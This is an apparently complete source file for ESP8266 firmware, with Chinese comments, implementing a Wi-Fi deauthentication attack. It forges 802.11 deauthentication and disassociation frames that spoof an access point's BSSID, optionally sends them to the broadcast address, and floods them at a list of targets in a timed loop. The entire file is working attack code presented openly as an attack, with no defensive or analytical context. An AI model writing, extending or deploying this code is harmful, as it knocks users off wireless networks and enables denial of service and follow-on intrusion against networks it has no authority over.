/*
 * Deauth攻击模块实现
 */

#include "deauth_attack.h"
#include <user_interface.h>

extern "C" {
    #include <wifi_ll.h>
}

static unsigned long last_deauth_time = 0;
static uint16_t current_deauth_index = 0;

void initDeauth() {
    clearDeauthTargets();
    deauth_running = false;
}

void buildDeauthFrame(deauth_frame_t* frame, const uint8_t* target, const uint8_t* bssid) {
    // Frame Control: Deauthentication (Type 0, Subtype 12)
    frame->frame_control = 0x00C0;
    frame->duration = 0x013A;
    
    memcpy(frame->destination, target, 6);
    memcpy(frame->source, bssid, 6);
    memcpy(frame->bssid, bssid, 6);
    
    frame->seq_ctrl = 0;
    frame->reason_code = 0x0007;  // Reason 7: Class 3 frame received from nonassociated STA
}

bool sendDeauthFrame(const uint8_t* target, const uint8_t* bssid, bool is_broadcast) {
    deauth_frame_t frame;
    uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    
    const uint8_t* dest = is_broadcast ? broadcast_mac : target;
    buildDeauthFrame(&frame, dest, bssid);
    
    // 使用wifi_send_pkt_freedom发送原始帧
    int ret = wifi_send_pkt_freedom((uint8_t*)&frame, sizeof(frame), 0);
    
    // 同时也发送Disassociation帧
    frame.frame_control = 0x00A0;  // Disassociation
    ret |= wifi_send_pkt_freedom((uint8_t*)&frame, sizeof(frame), 0);
    
    return ret == 0;
}

bool addDeauthTarget(const uint8_t* target, const uint8_t* bssid, bool is_broadcast) {
    if (deauth_target_count >= MAX_DEAUTH_TARGETS) {
        return false;
    }
    
    // 检查是否已存在
    for (int i = 0; i < deauth_target_count; i++) {
        if (memcmp(deauth_targets[i].target, target, 6) == 0 &&
            memcmp(deauth_targets[i].bssid, bssid, 6) == 0) {
            return true;  // 已存在
        }
    }
    
    memcpy(deauth_targets[deauth_target_count].target, target, 6);
    memcpy(deauth_targets[deauth_target_count].bssid, bssid, 6);
    deauth_targets[deauth_target_count].is_broadcast = is_broadcast;
    deauth_targets[deauth_target_count].enabled = true;
    deauth_target_count++;
    
    Serial.printf("添加Deauth目标: %s -> %s\n", 
                  macToString(target).c_str(), 
                  macToString(bssid).c_str());
    
    return true;
}

bool removeDeauthTarget(uint16_t index) {
    if (index >= deauth_target_count) {
        return false;
    }
    
    // 移动后面的元素
    for (int i = index; i < deauth_target_count - 1; i++) {
        memcpy(&deauth_targets[i], &deauth_targets[i + 1], sizeof(Deauth_Target));
    }
    
    deauth_target_count--;
    return true;
}

void clearDeauthTargets() {
    deauth_target_count = 0;
    memset(deauth_targets, 0, sizeof(deauth_targets));
}

void startDeauthAttack() {
    if (deauth_target_count == 0) {
        Serial.println("没有Deauth目标");
        return;
    }
    
    deauth_running = true;
    last_deauth_time = 0;
    current_deauth_index = 0;
    
    Serial.printf("开始Deauth攻击，目标数: %d\n", deauth_target_count);
}

void stopDeauthAttack() {
    deauth_running = false;
    Serial.println("停止Deauth攻击");
}

void deauthLoop() {
    if (!deauth_running || deauth_target_count == 0) {
        return;
    }
    
    unsigned long now = millis();
    if (now - last_deauth_time < DEAUTH_INTERVAL_MS) {
        return;
    }
    
    last_deauth_time = now;
    
    // 对每个目标发送Deauth包
    for (int i = 0; i < deauth_target_count; i++) {
        if (!deauth_targets[i].enabled) continue;
        
        setChannel(ap_list[findAPByBSSID(deauth_targets[i].bssid)].channel);
        delay(1);
        
        for (int p = 0; p < DEAUTH_PACKETS_PER_TARGET; p++) {
            sendDeauthFrame(
                deauth_targets[i].target,
                deauth_targets[i].bssid,
                deauth_targets[i].is_broadcast
            );
            delay(1);
        }
    }
}
